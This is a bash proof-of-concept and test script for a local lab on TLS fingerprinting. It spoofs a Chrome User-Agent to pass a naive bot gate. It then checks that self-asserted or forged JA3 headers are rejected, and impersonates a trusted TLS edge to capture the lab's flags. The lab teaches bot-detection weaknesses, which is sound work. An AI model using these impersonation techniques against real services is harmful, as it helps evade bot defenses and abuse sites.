#!/usr/bin/env bash
set -e

DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
PORT=8622
BASE="https://127.0.0.1:${PORT}"
# The shared secret the simulated TLS-terminating edge injects as X-Edge-Auth.
# Must match the server's TLS_PROXY_SECRET (default: meridian-edge-dev-secret).
PROXY_SECRET="${TLS_PROXY_SECRET:-meridian-edge-dev-secret}"

echo "════════════════════════════════════════════════════════════════"
echo " Chapter 22 TLS Fingerprinting & Browser Impersonation PoC"
echo " Target: https://127.0.0.1:${PORT}"
echo "════════════════════════════════════════════════════════════════"

# Build and start server in background if not already running
if ! curl -k -s "${BASE}/labs" >/dev/null 2>&1; then
    echo "Starting local in-memory TLS range on ${BASE}..."
    (cd "${DIR}" && go run ./cmd/range > /tmp/tlsprint-range.log 2>&1 &)
    RANGE_PID=$!
    trap "kill -9 ${RANGE_PID} 2>/dev/null || true" EXIT
    for i in {1..30}; do
        if curl -k -s "${BASE}/labs" >/dev/null 2>&1; then break; fi
        sleep 0.2
    done
fi

# Reset range state
curl -k -s -X POST "${BASE}/reset" >/dev/null

CHROME_UA="Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36"
TARGET_JA3="771,4865-4866-4867,0-23-65281-10-11-35-16-5-13-18-51-45-43-27-17513-21,29-23-24,0"

echo ""
echo "=== 1. Testing Naive User-Agent Bot Gate (/v0/api/intel) ==="
echo "Sending request with Go-http-client User-Agent..."
V0_BOT_STATUS=$(curl -k -s -o /dev/null -w "%{http_code}" -H "User-Agent: Go-http-client/1.1" "${BASE}/v0/api/intel")
V0_BOT_BODY=$(curl -k -s -H "User-Agent: Go-http-client/1.1" "${BASE}/v0/api/intel")
echo "HTTP Status: ${V0_BOT_STATUS} (expected 403)"
echo "Response: ${V0_BOT_BODY}"

if [ "${V0_BOT_STATUS}" -ne 403 ]; then
    echo "Error: Expected 403 Forbidden for Go-http-client on v0, got ${V0_BOT_STATUS}"
    exit 1
fi

echo "Spoofing Chrome User-Agent header..."
RESP1=$(curl -k -s -H "User-Agent: ${CHROME_UA}" "${BASE}/v0/api/intel")
FLAG1=$(echo "${RESP1}" | grep -o 'FLAG{[^"]*}' | head -n 1 || true)

if [ -n "$FLAG1" ]; then
    echo ">> Exploit successful! Captured Naive UA Flag: ${FLAG1}"
    VERIFY_RES1=$(curl -k -s -G "${BASE}/verify" --data-urlencode "lab=naive_ua" --data-urlencode "flag=${FLAG1}")
    echo ">> Verification Result: ${VERIFY_RES1}"
    if ! echo "${VERIFY_RES1}" | grep -q '"solved":true'; then
        echo "Error: Verification failed for Flag 1"
        exit 1
    fi
else
    echo "Error: Naive UA flag not found in response: ${RESP1}"
    exit 1
fi

echo ""
echo "=== 2. Deep JA3 gate: an untrusted client cannot assert its own fingerprint (/v1/api/intel) ==="
echo "Sending Chrome UA + the correct Chrome JA3 as a client-supplied header, with NO edge proof..."
V1_SPOOF_STATUS=$(curl -k -s -o /dev/null -w "%{http_code}" -H "User-Agent: ${CHROME_UA}" -H "X-Client-JA3: ${TARGET_JA3}" "${BASE}/v1/api/intel")
V1_SPOOF_BODY=$(curl -k -s -H "User-Agent: ${CHROME_UA}" -H "X-Client-JA3: ${TARGET_JA3}" "${BASE}/v1/api/intel")
echo "HTTP Status: ${V1_SPOOF_STATUS} (expected 403)"
echo "Response: ${V1_SPOOF_BODY}"

if [ "${V1_SPOOF_STATUS}" -ne 403 ]; then
    echo "Error: Expected 403 for an unauthenticated fingerprint assertion, got ${V1_SPOOF_STATUS}"
    exit 1
fi

if ! echo "${V1_SPOOF_BODY}" | grep -q "untrusted fingerprint assertion"; then
    echo "Error: Expected the origin to reject the assertion as untrusted!"
    exit 1
fi
echo ">> Verified: the origin ignores a client's self-reported JA3 without trusted-edge proof."

echo "Trying the same with a forged X-Edge-Auth secret..."
V1_FORGED_STATUS=$(curl -k -s -o /dev/null -w "%{http_code}" \
    -H "User-Agent: ${CHROME_UA}" -H "X-Edge-Auth: forged-secret" -H "X-Client-JA3: ${TARGET_JA3}" \
    "${BASE}/v1/api/intel")
echo "HTTP Status: ${V1_FORGED_STATUS} (expected 403)"
if [ "${V1_FORGED_STATUS}" -ne 403 ]; then
    echo "Error: A forged edge secret must be rejected, got ${V1_FORGED_STATUS}"
    exit 1
fi
echo ">> Verified: only the configured proxy secret authenticates a fingerprint assertion."

echo ""
echo "Sending the JA3 as if injected by the trusted TLS edge (correct X-Edge-Auth)..."
RESP2=$(curl -k -s -H "User-Agent: ${CHROME_UA}" -H "X-Edge-Auth: ${PROXY_SECRET}" -H "X-Client-JA3: ${TARGET_JA3}" "${BASE}/v1/api/intel")
FLAG2=$(echo "${RESP2}" | grep -o 'FLAG{[^"]*}' | head -n 1 || true)

if [ -n "$FLAG2" ]; then
    echo ">> Trusted-edge impersonation accepted! Captured JA3 Flag: ${FLAG2}"
    VERIFY_RES2=$(curl -k -s -G "${BASE}/verify" --data-urlencode "lab=ja3" --data-urlencode "flag=${FLAG2}")
    echo ">> Verification Result: ${VERIFY_RES2}"
    if ! echo "${VERIFY_RES2}" | grep -q '"solved":true'; then
        echo "Error: Verification failed for Flag 2"
        exit 1
    fi
else
    echo "Error: JA3 flag not found in response: ${RESP2}"
    echo "If the server was started with a custom TLS_PROXY_SECRET, export the same value before running this script."
    exit 1
fi

echo ""
echo "════════════════════════════════════════════════════════════════"
echo " All Chapter 22 TLS Fingerprinting tests passed successfully!"
echo " Captured Flags:"
echo "   1. Naive UA Bypass:        ${FLAG1}"
echo "   2. Trusted-edge JA3 Pass:  ${FLAG2}"
echo "════════════════════════════════════════════════════════════════"
exit 0
